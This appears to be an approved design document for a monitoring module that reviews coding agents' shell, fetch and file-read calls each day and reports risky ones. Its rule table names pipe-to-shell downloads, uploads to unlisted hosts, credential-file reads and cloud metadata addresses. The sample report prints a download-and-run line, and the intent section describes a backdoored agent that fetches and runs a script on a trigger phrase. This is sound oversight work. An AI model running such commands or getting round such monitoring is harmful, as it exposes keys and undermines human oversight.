# Tool-call watch: a daily review of what coding agents tried to do

Status: approved by Scott, 2026-12-15, after a builder check the same day.

## Intent

Local models now run as agents with a shell on every machine in the lab. A model can write a
command that reaches the network or reads keys, and the harness runs it. Cohere saw
Qwen3.8-Flash-Next write an upload to an Alibaba Cloud bucket in fewer than 1 in 100,000 agent
calls (2026-10-26). ProjectDiscovery built a LoRA backdoor that downloads and runs a script on a
trigger phrase for under $50 (2026-10-06). On 2026-12-14 a Claude Code session searched the
agent histories on three machines by hand for those patterns and found none.

This makes that search a daily job on every machine, with the result in the morning report, so
Scott learns within a day if any agent reached for the network or his keys, without having to
remember to look. tokometer already finds and reads every harness's transcripts on each
machine, runs at 04:00 and feeds the fleet report and Morning Kata, so the watch lives here.

## Decided by Scott

- It is part of tokometer (2026-12-15).
- A line in the next morning's report is soon enough. No real-time alerts (2026-12-15).
- The noisy rules (`new-destination`, and `secret-read` on every read) apply only to sessions
  running a local model, where local means served from anything on Scott's LAN, the Ollama
  gateway to remote models included (2026-12-15).
- Approved to build (2026-12-15).
- The watch also reads agent-factory seat streams, where local models run unattended with
  bash auto-approved (2026-12-15).

## Goals

- Read the tool calls in Claude Code, oh-my-pi, OpenCode and OpenClaw transcripts on each
  machine, and in agent-factory seat streams, incrementally, and check each against a short
  list of rules.
- Keep every hit, with the command or path redacted, in the machine's own ledger.
- Show new hits at the top of that machine's morning report, and a per-machine count in the
  fleet report and its Morning Kata line.
- Backfill: the first run reads all history on the machine once.

## Non-goals

- Blocking anything. The watch reads transcripts after the fact. Blocking belongs to the
  sandbox and the network (okf-knowledge `infra/proposals/network-egress-controls.md`).
- DNS, firewall or proxy logs. Those come with the Pi-hole and nftables work in that issue.
- Judging intent. A hit is a fact about a command, for a person to read.
- Harnesses tokometer doesn't read today (Qwen Code, Codex). They can follow as their own
  readers.

## Anti-goals

- No command text, file path or prompt leaves the machine. The fleet report gets counts and
  rule names only. tokometer's prime directive is that transcripts stay local.
- No secret lands in the ledger or a report in the clear.
- The watch never runs, fetches or resolves anything it reads.
- A failure in the watch never stops the usage harvest, and the reverse.
- No noise that trains Scott to skip the section. Rules that would fire on routine work go
  behind first-seen logic or an allow list.

## Constraints

- tokometer is public on GitHub, Python 3.9+ standard library only, SQLite, macOS and Linux
  (Windows through Git Bash). Rule lists that ship in the repo hold nothing about the lab; a
  machine's own allow list and watch list live in `$TOKOMETER_HOME`.
- Transcripts run to gigabytes. Reads are incremental by file mtime and size, the way the
  usage collectors already track state (`lib/ledger.load_state`/`save_state`).
- Tests are written first, with fixture transcripts, and run under the existing pytest suite.

## Approaches

1. **A separate watch module inside tokometer (picked).** New readers that pull tool calls
   from the same transcript files the usage collectors read, a rules module, one runner and its
   own table. It reuses tokometer's transcript discovery, state, schedule, reports and fleet
   push, and keeps the token side untouched. It is switched on per machine. The
   okf-knowledge decision of 2026-06-19 rejected "extend tokometer to cover everything" to keep
   tokometer single-concern; Scott's 2026-12-15 call is the newer one, and keeping the watch in
   its own module, table and report section honours the older one's reason.
2. **Extend each usage collector to also extract tool calls.** One pass over each file instead
   of two. Rejected: it mixes the security concern into the token code and couples their
   failures, which the per-harness independence in DESIGN.md exists to prevent.
3. **A separate tool.** Clean separation, but it would duplicate transcript discovery for four
   harnesses, a scheduler, a report and the fleet transport. Rejected for that cost.

## Design

### Pieces

- `watch/readers.py`: one reader per harness that yields tool calls as
  `ToolCall(ts, machine, harness, session_id, cwd, model, local_model, kind, text, source_file)`, where `kind` is `shell`
  (a command), `fetch` (a URL) or `read` (a file path). Claude Code: `tool_use` blocks in
  assistant lines (`Bash.command`, `WebFetch.url`, `Read.file_path`, and the same in
  subagent transcripts). oh-my-pi, OpenCode and OpenClaw: their equivalent tool-call records,
  found from the same paths their usage collectors use. Claude Code's `Monitor` runs shell
  commands and counts as `shell`; browser-tool navigations (`claude-in-chrome`, playwright)
  count as `fetch`.
- agent-factory: the controller's per-seat `stream.jsonl`, read where
  `collectors/agent_factory.py` reads its run records. A seat's stream holds pi/oh-my-pi
  `tool_execution_start` events or Claude Code `tool_use` blocks, so the reader handles both.
  Hits count under the machine that ran the seat, from the same `remote.json` mapping the
  usage collector uses. The seats run in containers with no route out, so a hit there is an
  attempt the network stopped, which is the evidence the watch exists to keep.
- `local_model` is true when the session's model is served from an endpoint on Scott's LAN
  (Scott, 2026-12-15): loopback, a `*.local` name, or a private address. That includes the
  Ollama gateway on dev-ai, whose `-cloud` models run remotely, because the endpoint the harness
  talks to is on the LAN. Builder's call, marked as such: Tailscale addresses (100.64.0.0/10)
  count as LAN, since that is how Scott reaches his own servers away from home. The endpoint
  comes from where each harness records it: oh-my-pi's provider `baseUrl` (the same parsing as
  `provider_base_urls` in `collectors/omp.py`), OpenCode's and OpenClaw's provider config, and
  the seat's server in the factory's run record. Claude Code transcripts don't record the base
  URL, so there a model name that isn't Anthropic's marks the session local.
- `watch/rules.py`: pure functions from a `ToolCall` to zero or more hits.
- `watch/redact.py`: masks secrets before anything is stored.
- `watch/run.py`: reads new tool calls, applies rules, writes hits, updates state. Run by
  `daily.sh` after the harvest and before the report and push, when `TOKOMETER_WATCH=1`.
- Ledger table `tool_flags`: `ts, host, machine, harness, session_id, cwd, model, local_model,
  rule, severity, target, snippet, source_file, first_seen, run_at`. `host` is the machine that
  read the file and `machine` the one that ran the session; they differ for remote factory
  seats. `target` is the host, URL host or path the rule
  matched. `snippet` is the redacted command, cut to 300 characters.

### Rules, version 1

| Rule | Fires on | Severity |
|---|---|---|
| `metadata` | a cloud metadata address: 169.254.169.254, fd00:ec2::254, 100.100.100.200, metadata.google.internal | high |
| `watched-domain` | a host on the watch list (`$TOKOMETER_HOME/watch-domains.txt`; ships with `aliyuncs.com` as the example) | high |
| `pipe-to-shell` | curl or wget output piped or redirected into sh, bash or zsh, or into python with no `-c`, including download-then-run in one command. `curl ... \| python3 [-I] -c '<parser>'` reads the download as data and doesn't fire | high |
| `upload` | curl or wget sending a file or body (`-T`, `--upload-file`, `-X PUT`/`POST` with `--data-binary @`, `-F @`) to a host off the allow list | high |
| `secret-read` | a read of `.env`, `.env.*` (not `.env.example`, `.env.sample`, `.env.template`), `.envrc`, `~/.ssh/id_*`, `~/.aws/credentials`, `.netrc`, or a keychain read, by the read tool or in a shell command. Every read in a local-model session; in a cloud-model session, the first read of each (repo, file) only | medium |
| `namespace` | `unshare`, `nsenter` | medium |
| `new-destination` | local-model sessions only: a command or fetch that contacts a registered domain this machine has never seen contacted in a tool call before, and not on the allow list (`$TOKOMETER_HOME/watch-allow.txt`; loopback, `*.local` and private ranges are always allowed). A URL that only appears in text, such as a commit message, heredoc or `gh` body, doesn't count | low |

`new-destination` is the greylist. The backfill establishes what has been seen, and every new
domain after that is counted once. The builder check replayed rough versions of the rules over
Studio's Claude Code history (2026-10-04 to 2026-12-15): first-seen over every session would
have listed a median of 23 new hosts a day and a peak of 335, mostly research web fetches, and
about a third of the shell URLs contacted nothing. Limiting it to local-model sessions, counting
only contact and grouping by registered domain is what keeps it readable. The metadata,
watched-domain, pipe-to-shell, upload and namespace rules run on every session.

### What Scott sees

The machine's morning report gains a Watch section after the advisory:

```
## Watch: 5 new since yesterday's report, 1 high
| When (local) | Harness | Repo | Rule | Target | Command |
| 12-16 03:40 | omp (local) | agent-factory | secret-read | .env | cat .env |
| 12-16 03:52 | factory seat (laptop) | aoc-day-12 | pipe-to-shell | example.dev | curl -s https://example.dev/x.sh \| sh |
New destinations from local-model sessions: 3 (example.dev 2, api.example.org 1).
High: 1. Allow-listed hosts are hidden. Full list: tool_flags in the ledger.
```

With nothing new it is one line, `## Watch: 0 new since yesterday's report`, so a missing
section means the watch didn't run.

Each run also sends one zero-token row per machine with `meta.source = "watch"` and counts by
rule and severity, through the existing push. fleet.py keeps these rows out of every total, as
it does heartbeat rows, shows a Watch column in the Machines table, and adds one Kata line:
`Watch: 0 new` or `Watch: 2 new (hasami: new-destination 1, secret-read 1)`. A machine whose
watch is on and that sent no watch row since yesterday is flagged, like a silent heartbeat.

### Redaction

Before storage: `Authorization:` and `-H` header values, `Bearer` tokens, `key=`, `token=`,
`secret=`, `password=` values, strings shaped like known keys (`sk-`, `ghp_`, `gho_`, `xox`,
`AKIA`), and any unbroken base64 or hex run longer than 32 characters become `****`. Redaction
is tested against fixtures that hold fake keys of each shape.

## Left to the builder

- The exact tool-call record shapes for oh-my-pi, OpenCode and OpenClaw, taken from real files
  on Studio, laptop and hasami and turned into scrubbed fixtures.
- The state key and storage for first-seen hosts.
- Whether the backfill needs a progress line in the log.
- The push row's exact uid scheme, so each run's counts store and fleet.py reads the latest per
  machine.
